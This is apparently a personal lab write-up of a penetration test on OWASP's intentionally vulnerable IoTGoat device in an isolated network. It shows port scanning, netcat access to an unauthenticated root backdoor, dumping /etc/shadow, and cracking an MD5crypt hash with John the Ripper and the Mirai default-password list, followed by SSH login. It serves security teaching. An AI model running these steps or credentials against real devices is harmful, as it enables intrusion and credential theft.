---
title: "IoTGoat Penetration Testing: Backdoor Exploitation and Offline Credential Auditing"
date: 2026-11-05 14:00:00 +0100
lab: "IoT Labs"
categories: [Labs, IoT Security]
tags: [iotgoat, openwrt, nmap, john-the-ripper, pentesting, owasp]
permalink: /posts/lab-iotgoat-penetration-testing/
description: "End-to-end penetration testing of an OWASP IoTGoat virtual device in an isolated network: service reconnaissance, backdoor analysis on TCP/5515, offline MD5crypt password auditing with John the Ripper, and SSH post-exploitation."
---

## Introduction

With the growing number of connected devices, embedded systems now occupy an increasingly important place in digital infrastructures. Their connectivity and the exposure of their network services, however, can introduce vulnerabilities that an attacker could exploit.

In this lab, I worked on a penetration testing workshop focused on connected devices, using **IoTGoat**, a deliberately vulnerable platform developed for educational purposes by OWASP.

The goal of this work is to practice a penetration testing methodology on an IoT device inside an isolated virtual environment. I set up a lab made of two virtual machines: a target machine running IoTGoat and an attacking machine running Kali Linux. This architecture allows every manipulation to take place without exposing any external system.

The work was organized into several complementary phases. I started with network reconnaissance to verify connectivity with the target and identify open TCP ports using Nmap. I then investigated a suspicious service detected on port 5515, before studying its interaction with the target machine and the mechanisms tied to a backdoor.

The next part of the workshop covers the analysis of system files holding user account information and password hashes. This data supports an offline auditing exercise, based on a password list from the SecLists project and the John the Ripper tool. Finally, I examined the consequences of compromised credentials through an SSH connection established on the target machine.

Through these steps, this lab let me work on several aspects of IoT security: network service reconnaissance, identification of unauthorized access mechanisms, credential security, and the risks tied to poorly configured remote administration services.

All tests were carried out exclusively inside the isolated virtual lab set up for this purpose.

## Environment Setup

### Overview of the IoTGoat Platform

For this workshop, I used **IoTGoat**, a vulnerable platform developed by OWASP for learning penetration testing on connected devices. The project simulates a realistic IoT environment by reproducing network services, APIs, and firmware representative of what can be found on a real connected device. This machine runs on an OpenWrt-based system, with a `BusyBox v1.28.4` shell, which required particular attention regarding the compatibility of standard Linux commands throughout the lab.

![IoTGoat OpenWrt environment](/assets/img/posts/Labs/IoT/01-iotgoat-vm-overview.png)
_*Figure 1: IoTGoat virtual machine interface running OpenWrt and BusyBox v1.28.4.*_

### Lab Architecture

I built an isolated lab using **VMware Workstation 25.0.1**, installed on a Linux host system. The architecture consists of two virtual machines:

| Machine | System | Role |
|---|---|---|
| VM1 | Kali Linux | Attacking machine |
| VM2 | IoTGoat | Vulnerable target machine |

I configured both machines on the same isolated virtual network, with no connection to the internet, in line with the security requirement for a contained environment during any offensive manipulation.

### Isolated Virtual Network Configuration

I assigned the following addressing scheme to the `192.168.56.0/24` network:

- Kali Linux: `192.168.56.30/24`, interface `eth0`
- IoTGoat: `192.168.56.20/24`, interface `eth0`

I configured both virtual machines' network adapters in `Host-only` mode, to guarantee an isolated network between the attacker and the target, with no connection to the internet. Both interfaces came up, and the routing tables on both machines showed a route to `192.168.56.0/24` via `eth0`.

### Connectivity Check

I validated connectivity between the two machines with a bidirectional ping test, which succeeded in both directions.

![Ping from Kali to IoTGoat](/assets/img/posts/Labs/IoT/02-ping-kali-to-iotgoat.png)
_*Figure 2: Successful ping test from Kali to IoTGoat.*_

![Ping from IoTGoat to Kali](/assets/img/posts/Labs/IoT/03-ping-iotgoat-to-kali.png)
_*Figure 3: Successful ping test from IoTGoat to Kali.*_

## Reconnaissance and Service Scanning

### Connectivity Check

Since connectivity between the attacking machine and the target had already been validated during the network setup, I moved directly to the active reconnaissance phase without further issues.

### Port Scanning

A full TCP SYN scan across all 65535 ports can be run with the following command, adapted to this lab's addressing:

```bash
sudo nmap -sS -p- 192.168.56.20 -T4 -oX file1.nmap
```

I found that this exhaustive scan requires a significant amount of time against this target: a reference run of this same scan reported a duration of 2621 seconds, roughly 43 minutes, to complete. Given this time constraint, I chose to target a restricted set of ports relevant to the lab instead of scanning the full range. I ran the following command:

```bash
sudo nmap -sS -p 22,53,80,443,5000,5515,65534 192.168.56.20 -T4 -oX file1.nmap
```

This choice is not a strictly exhaustive scan, but it stays consistent with the goal of this step, which is to identify the active services on the target ahead of the following steps.

![Nmap targeted scan](/assets/img/posts/Labs/IoT/04-nmap-targeted-scan.png)
_*Figure 4: Nmap scan result on the targeted ports of the IoTGoat machine.*_

### Results Analysis

The scan revealed the following ports on the IoTGoat machine:

| Port | State | Service |
|---|---|---|
| 22/tcp | open | ssh |
| 53/tcp | open | domain |
| 80/tcp | open | http |
| 443/tcp | open | https |
| 5000/tcp | closed | upnp |
| 5515/tcp | open | unknown |
| 65534/tcp | open | unknown |

I noticed that port `5000/tcp` is closed on my instance, while it appears open on a reference run of this same lab. This difference could be explained by a service not starting automatically on the image used, or by a version variation between IoTGoat VM builds. I did not attempt to force this port open, since it was not needed for the rest of the lab.

The port that draws my attention for the next steps is port `5515/tcp`, flagged as `unknown` by nmap, meaning the service behind it could not be matched to a known signature. This is the suspicious service to investigate in the next step.

## Identifying a Suspicious Service

### Identifying TCP Port 5515

The scan from the previous section revealed an open service on port `5515/tcp`, unrecognized by nmap's signature database (`unknown`). Since this is not a standard port, it is a point of interest for further analysis.

### Targeted Scan and Service Identification

I ran a targeted scan on this port to confirm its state:

```bash
sudo nmap -p 5515 192.168.56.20
```

```text
PORT     STATE SERVICE
5515/tcp open  unknown
MAC Address: 00:0C:29:95:FF:9F (VMware)
```

![Nmap port 5515 open](/assets/img/posts/Labs/IoT/05-nmap-port-5515-open.png)
_*Figure 5: Confirmation that port 5515/tcp is open on IoTGoat.*_

This first scan confirms the open state of the port but does not identify the service. I then ran a version detection scan with the `-sV` option:

```bash
sudo nmap -sV -p 5515 192.168.56.20
```

This scan took 139.59 seconds to run and did not let nmap match the service to a known signature in its database (`service unrecognized despite returning data`). However, the fingerprint captured by nmap contains plaintext returned by the service, which directly reveals its nature:

```text
[***]Successfully Connected to IoTGoat's Backdoor[***]
```

I also noticed, across the different probes sent by nmap (GetRequest, HTTPOptions, RTSPRequest, Help...), that the service consistently responds with messages of the form `sh: <probe text>: not found`. This shows that the data received on this port is not handled by a structured application protocol, but is passed directly to the machine's `sh` shell interpreter, which attempts to execute it as shell commands and fails to recognize them.

![Nmap service fingerprint on port 5515](/assets/img/posts/Labs/IoT/06-nmap-port-5515-fingerprint.png)
_*Figure 6: Nmap service fingerprint on port 5515, revealing the "Successfully Connected to IoTGoat's Backdoor" message and the shell-like behavior of the service.*_

### Interpreting the Results

The fingerprint analysis lets me conclude that port 5515/tcp hosts a service deliberately designed as a backdoor on IoTGoat, for educational purposes. The explicit welcome message (`Successfully Connected to IoTGoat's Backdoor`) leaves no doubt about the intent of this service. The observed behavior, where any data sent is interpreted as a shell command, suggests that this service pipes the TCP stream input directly to a command interpreter on the target machine, with no prior authentication. This means a simple TCP connection to this port, with no further exploitation step, could be enough to execute commands on IoTGoat. I distinguish here between a plain TCP connection accepted by the service and actual code execution, which will only be confirmed by interacting manually with the service in the next step to check whether commands can actually be run.

## Backdoor Exploitation and Analysis

### TCP Connection with Netcat

I established a TCP connection to port 5515 of the target using netcat, to confirm interactively the nature of the service identified during the previous scan:

```bash
nc -nv 192.168.56.20 5515
```

```text
(UNKNOWN) [192.168.56.20] 5515 (?) open
[***]Successfully Connected to IoTGoat's Backdoor[***]
```

![Netcat connection to backdoor](/assets/img/posts/Labs/IoT/07-netcat-backdoor-shell.png)
_*Figure 7: Connection established with the backdoor service on port 5515 via netcat.*_

### Exploring System Accounts

Once connected, I immediately tested whether the service executed shell commands, by sending the `id` command:

```bash
id
```

```text
uid=0(root) gid=0(root)
```

This result confirms that the connection to port 5515 gives direct access to a command interpreter running with `root` privileges, with no authentication whatsoever. This is a full and immediate compromise of the machine, not a mere TCP connection accepted by the service.

I then displayed the `/etc/passwd` file to inventory the system accounts present on the machine:

```bash
cat /etc/passwd
```

```text
root:x:0:0:root:/root:/bin/ash
daemon:*:1:1:daemon:/var:/bin/false
ftp:*:55:55:ftp:/home/ftp:/bin/false
network:*:101:101:network:/var:/bin/false
nobody:*:65534:65534:nobody:/var:/bin/false
dnsmasq:x:453:453:dnsmasq:/var/run/dnsmasq:/bin/false
iotgoatuser:x:1000:1000::/root:/bin/ash
```

![Contents of /etc/passwd](/assets/img/posts/Labs/IoT/08-etc-passwd-dump.png)
_*Figure 8: Contents of the /etc/passwd file obtained via the backdoor on IoTGoat.*_

I notice the presence of two accounts with an interactive shell (`/bin/ash`): `root` and `iotgoatuser`. The other accounts (`daemon`, `ftp`, `network`, `nobody`, `dnsmasq`) are system accounts with no usable shell (`/bin/false`), used by internal services and not meant for interactive login. The password field for `root` and `iotgoatuser` is marked `x`, meaning their actual hashes are stored in the `/etc/shadow` file, examined in the next step.

### Analyzing the Shadow File

I displayed the `/etc/shadow` file to examine the password hashes tied to the accounts identified previously:

```bash
cat /etc/shadow
```

```text
root:$1$Jl7H1VOG$Wgw2F/C.nLNTC.4pwDa4H1:18145:0:99999:7:::
daemon:*:0:0:99999:7:::
ftp:*:0:0:99999:7:::
network:*:0:0:99999:7:::
nobody:*:0:0:99999:7:::
dnsmasq:x:0:0:99999:7:::
dnsmasq:x:0:0:99999:7:::
iotgoatuser:$1$79bz0K8z$Ii6Q/if83F1QodGmkb4Ah.:18145:0:99999:7:::
```

![Contents of /etc/shadow](/assets/img/posts/Labs/IoT/09-etc-shadow-dump.png)
_*Figure 9: Contents of the /etc/shadow file obtained via the backdoor on IoTGoat.*_

Only the `root` and `iotgoatuser` accounts have a usable hash, consistent with what was observed in `/etc/passwd`. The other accounts show either `*` (locked account, no password login possible) or `x` with no real hash attached in this extract (`dnsmasq`), which rules them out of any brute-force attempt.

The format of both usable hashes starts with `$1$`, which identifies the `MD5crypt` algorithm according to the Modular Crypt Format convention: the first field between `$` signs indicates the algorithm (`1` for MD5crypt), the second field is the salt (`Jl7H1VOG` for root, `79bz0K8z` for iotgoatuser), and the third field is the resulting hash. I note that this algorithm is now considered weak for password protection, being fast to compute and therefore vulnerable to offline dictionary or brute-force attacks, which fits the educational purpose of this step.

### Preparing the Hashes with Unshadow

I first tried running the `unshadow` command directly inside the netcat session connected to IoTGoat, which produced an error: `sh: unshadow: not found`. This message, in the same format as the ones observed in the nmap fingerprint of the backdoor service, made me realize the command had been run on the wrong machine: `unshadow` is an offline auditing tool provided by the John the Ripper suite, meant to run on the attacking machine (Kali), from local copies of the `passwd` and `shadow` files, not on the target itself.

I therefore recreated two files locally on Kali, `passwd` and `shadow`, copying over the exact content previously observed through the backdoor. I then ran the original command, this time on Kali:

```bash
unshadow passwd shadow > hash.txt
```

```bash
cat hash.txt
```

```text
root:$1$Jl7H1VOG$Wgw2F/C.nLNTC.4pwDa4H1:0:0:root:/root:/bin/ash
daemon:*:1:1:daemon:/var:/bin/false
ftp:*:55:55:ftp:/home/ftp:/bin/false
network:*:101:101:network:/var:/bin/false
nobody:*:65534:65534:nobody:/var:/bin/false
dnsmasq:x:453:453:dnsmasq:/var/run/dnsmasq:/bin/false
iotgoatuser:$1$79bz0K8z$Ii6Q/if83F1QodGmkb4Ah.:1000:1000::/root:/bin/ash
```

![Combined hash.txt generated by unshadow](/assets/img/posts/Labs/IoT/10-unshadow-hash-txt.png)
_*Figure 10: hash.txt file generated by unshadow, combining the passwd and shadow fields for the IoTGoat accounts.*_

The `hash.txt` file combines, for each account, the information from `/etc/passwd` with the matching hash extracted from `/etc/shadow`, in the format expected by offline password auditing tools. I observe that only the `root` and `iotgoatuser` accounts show a usable hash (`$1$...`), the other accounts keeping their `*` placeholder or a field with no real hash, confirming they are not eligible for a cracking attempt.

## Password Auditing

### Retrieving the Mirai Wordlist

For this step, I had to temporarily add a NAT network adapter to my Kali VM, alongside the existing Host-only adapter, to get internet access for downloading the wordlist. I downloaded the password list tied to the Mirai malware from the SecLists repository:

```bash
curl -L -o ~/mirai-botnet.txt https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Malware/mirai-botnet.txt
```

The download completed successfully, for a 778-byte file.

### Analyzing and Extracting Credentials

I checked the size and structure of the file obtained:

```bash
wc -l ~/mirai-botnet.txt
head -n 40 ~/mirai-botnet.txt
```

The file contains 60 lines, each in the format `username password`, separated by a single space. I confirmed this format directly on an excerpt of the file before using `cut`, rather than assuming it, since the separator can vary between wordlists.

![Mirai wordlist preview](/assets/img/posts/Labs/IoT/11-mirai-botnet-wordlist.png)
_*Figure 11: First 40 lines of the mirai-botnet.txt file.*_

I extracted the username column as a check:

```bash
cut -d " " -f1 ~/mirai-botnet.txt
```

### Preparing the Password List

I then extracted the second column, corresponding to passwords, and redirected the result to a dedicated file:

```bash
cut -d " " -f2 ~/mirai-botnet.txt > passlist.txt
```

```bash
wc -l passlist.txt
head -n 10 passlist.txt
```

```text
60 passlist.txt
xc3511
vizxv
admin
admin
888888
xmhdipc
default
jauntech
123456
54321
```

![Extracted passlist.txt](/assets/img/posts/Labs/IoT/12-passlist-extracted.png)
_*Figure 12: passlist.txt file containing the 60 passwords extracted from the Mirai wordlist.*_

The `passlist.txt` file contains the 60 expected passwords, ready to be used as a dictionary for the John the Ripper audit.

### Auditing with John the Ripper

I ran John the Ripper in dictionary mode on the `hash.txt` file, using the wordlist extracted in the previous step:

```bash
john hash.txt -w=passlist.txt
```

```text
Warning: detected hash type "md5crypt", but the string is also recognized as "md5crypt-long"
Use the "--format=md5crypt-long" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 2 password hashes with 2 different salts (md5crypt, crypt(3) $1$ (and variants) [MD5 256/256 AVX2 8x3])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
Warning: Only 59 candidates left, minimum 96 needed for performance.
7ujMko0vizxv     (iotgoatuser)
1g 0:00:00:00 DONE (2026-11-05 11:58) 100.0g/s 5900p/s 11800c/s 11800C/s xc3511..fucker
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

![John the Ripper cracking output](/assets/img/posts/Labs/IoT/13-john-cracked-iotgoatuser.png)
_*Figure 13: John the Ripper audit result on hash.txt with the Mirai wordlist.*_

John flagged the detected hash type as `md5crypt`, while noting it could also be the `md5crypt-long` variant; I did not force this alternative format, since the default format already produced a usable result. The tool also warned that the wordlist, with only 59 usable candidates, was below the recommended threshold of 96 for optimal parallelization performance, which fits the intentionally small size of this educational wordlist.

### Results Analysis

Out of the two loaded hashes, only one was successfully cracked: the `iotgoatuser` account, whose plaintext password is `7ujMko0vizxv`. The `root` account's hash was not recovered through this attack, since the Mirai wordlist used did not contain the matching password.

This attack clearly illustrates the difference between a dictionary attack and an exhaustive brute-force search. The dictionary attack run here only tests a restricted, targeted set of plausible passwords (drawn in this case from the list of default credentials historically used by the Mirai malware to compromise connected devices), which makes it fast but limited to whatever the list contains. An exhaustive brute-force search, in contrast, would systematically test every possible character combination up to a given length, guaranteeing the password will be found if it exists, at the cost of potentially significant computation time depending on its complexity. The fact that `root`'s password was not found here does not mean it is unbreakable, only that it does not appear in this restricted list of 60 entries.

The password obtained for `iotgoatuser`, while syntactically resembling a complex password (uppercase, lowercase, digits), remains a documented default credential associated with IoT devices compromised by Mirai, which highlights the risk of leaving default credentials unchanged after deployment.

## Post-Exploitation: SSH Access

### SSH Login with the Compromised Account

I attempted to establish an SSH connection to IoTGoat with the `iotgoatuser` account and the password `7ujMko0vizxv` obtained from the John the Ripper audit:

```bash
ssh iotgoatuser@192.168.56.20
```

### Resolving a Compatibility Issue

This first attempt failed with the following message:

```text
Unable to negotiate with 192.168.56.20 port 22: no matching host key type found. Their offer: ssh-rsa
```

This behavior was expected. It stems from the fact that recent OpenSSH clients disable the `ssh-rsa` algorithm by default for host key negotiation, this algorithm being considered weak since it relies on SHA-1. IoTGoat, based on an older OpenWrt release, only offers this algorithm for its SSH host key, hence the incompatibility.

I resolved this by explicitly forcing the client to accept this algorithm:

```bash
ssh -oHostKeyAlgorithms=ssh-rsa iotgoatuser@192.168.56.20
```

```text
The authenticity of host '192.168.56.20 (192.168.56.20)' can't be established.
RSA key fingerprint is SHA256:6nbbVegGMqSx0z+tw+Zn/0qDrr6wmsbVFGPvpRXAK6U
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.56.20' (RSA) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm. **
** This session may be vulnerable to "store now, decrypt later" attacks. **
** The server may need to be upgraded. See https://openssh.com/pq.html **
iotgoatuser@192.168.56.20's password:
Permission denied, please try again.
iotgoatuser@192.168.56.20's password:
Permission denied, please try again.
iotgoatuser@192.168.56.20's password:
```

Since this was the very first connection to this machine, the SSH client asked for confirmation of the host key fingerprint, which I accepted. I also noticed an OpenSSH warning about the absence of a post-quantum key exchange algorithm on this session, a general security note unrelated to the compatibility issue handled above. I hit two authentication failures due to typos on the password, before getting a successful login on the third attempt with the correct password.

![Successful SSH login as iotgoatuser](/assets/img/posts/Labs/IoT/14-ssh-iotgoatuser-access.png)
_*Figure 14: Successful SSH login with the iotgoatuser account after resolving the host key algorithm incompatibility.*_

### Verifying and Analyzing the Access Obtained

Once connected, I checked the identity and privileges of the account used:

```bash
id
```

```text
uid=1000(iotgoatuser) gid=1000 groups=1000
```

This result confirms that the SSH session is established with a standard, non-privileged user account (`uid=1000`), as opposed to the root access obtained directly and without authentication through the backdoor on port 5515. This difference illustrates two distinct compromise paths on the same machine: one exploiting a poorly secured service for immediate root access, the other resulting from a successful password audit granting access to an account with more limited privileges. An attacker only holding this SSH access would need an additional privilege escalation step to reach root, which was not explored in this lab.

## Conclusion

This workshop let me run through a complete penetration testing methodology on an IoT device, from setting up the lab to post-exploitation.

The first difficulty encountered was not tied to the intrusion itself, but to the isolated virtual network setup: despite an apparently correct software configuration (interfaces up, routes present, adapters on the same host-only network), communication between the two machines was completely absent at the link layer. This case showed me the value of diagnosing methodically, layer by layer, instead of reconfiguring the whole lab without understanding the root cause.

The reconnaissance phase confirmed the presence of several standard services on IoTGoat, along with an unidentified service on port 5515. Analysis of this port revealed a deliberately exposed backdoor, giving immediate root shell access with no authentication at all, simply by connecting to it over TCP. This point concretely illustrates the risk posed by an exposed network service with no access control, even on a device that is otherwise properly administered.

Extracting the `passwd` and `shadow` files through this backdoor, then processing them with `unshadow` and John the Ripper, let me crack the `iotgoatuser` account's password using a small, 60-entry educational wordlist drawn from the Mirai malware, without managing to crack the root account's password with this same restricted list. This partial result clearly illustrates the limits of a dictionary attack against an exhaustive search, and the decisive role played by the quality and size of the wordlist used.

Finally, the SSH connection with the compromised account confirmed the password was usable in practice, while showing that this access remained limited to standard user privileges this time, unlike the direct root access obtained through the backdoor on port 5515.

This lab let me work hands-on through a realistic attack chain against a connected device, from reconnaissance to post-exploitation, and better understand why practices like exposing unauthenticated services or reusing default credentials remain common attack vectors on IoT devices.